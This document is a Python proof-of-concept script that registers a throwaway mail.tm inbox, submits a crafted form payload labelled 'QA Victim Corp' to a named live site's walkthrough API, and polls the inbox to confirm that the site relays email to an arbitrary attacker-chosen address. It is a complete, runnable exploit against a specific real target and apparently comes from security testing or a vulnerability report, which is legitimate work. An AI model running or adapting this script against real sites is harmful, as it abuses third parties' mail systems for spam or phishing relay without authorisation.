import urllib.request, urllib.error, json, time, ssl, random, string, os
ctx = ssl.create_default_context()
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "poc_screenshots")
os.makedirs(OUT, exist_ok=True)

def jreq(url, data=None, method=None, token=None, timeout=20):
    h={"Content-Type":"application/json","Accept":"application/json"}
    if token: h["Authorization"]="Bearer "+token
    body=json.dumps(data).encode() if data is not None else None
    r=urllib.request.Request(url,data=body,method=method or ("POST" if data is not None else "GET"),headers=h)
    try:
        with urllib.request.urlopen(r,timeout=timeout,context=ctx) as resp:
            raw=resp.read()
            try: return resp.status,json.loads(raw)
            except: return resp.status,raw[:300]
    except urllib.error.HTTPError as e:
        raw=e.read()
        try: return e.code,json.loads(raw)
        except: return e.code,raw[:300]
    except Exception as e:
        return "ERR",str(e)

def rand(n=8): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(n))

st,dom=jreq("https://api.mail.tm/domains")
items=dom.get('hydra:member',[]) if isinstance(dom,dict) else (dom if isinstance(dom,list) else [])
domain=(items[0].get('domain') if isinstance(items[0],dict) else str(items[0]))
addr=f"qa{rand()}@{domain}"; pw="Str0ngPass!"+rand(4)
print("inbox:",addr)
print("create:",jreq("https://api.mail.tm/accounts",{"address":addr,"password":pw})[0])
st,tok=jreq("https://api.mail.tm/token",{"address":addr,"password":pw}); token=tok.get("token")
marker="RELAY"+rand(4)
payload={"name":"QA Relay "+marker,"email":addr,"company":"QA Victim Corp",
         "industry":"IT","priority":"Security","message":"relay proof "+marker}
print("walkthrough:",jreq("https://ami.kodegiri.com/api/walkthrough",payload)[0])
found=None
for i in range(12):
    time.sleep(10)
    st,msgs=jreq("https://api.mail.tm/messages",token=token)
    members=msgs if isinstance(msgs,list) else (msgs.get('hydra:member',[]) if isinstance(msgs,dict) else [])
    print(f"t+{(i+1)*10}s messages={len(members)}")
    if members: found=members[0]; break
if found:
    st,full=jreq(f"https://api.mail.tm/messages/{found['id']}",token=token)
    path=os.path.join(OUT,"email_relay_message.json")
    open(path,"w",encoding="utf-8").write(json.dumps(full,indent=2,ensure_ascii=False))
    print("saved:",path)
    print("FROM:",full.get("from"))
    print("TO:",full.get("to"))
    print("SUBJECT:",full.get("subject"))
    print("MARKER_IN_BODY:", marker in json.dumps(full))
    print("--- text ---")
    print((full.get("text") or "")[:400])
else:
    print("no email")
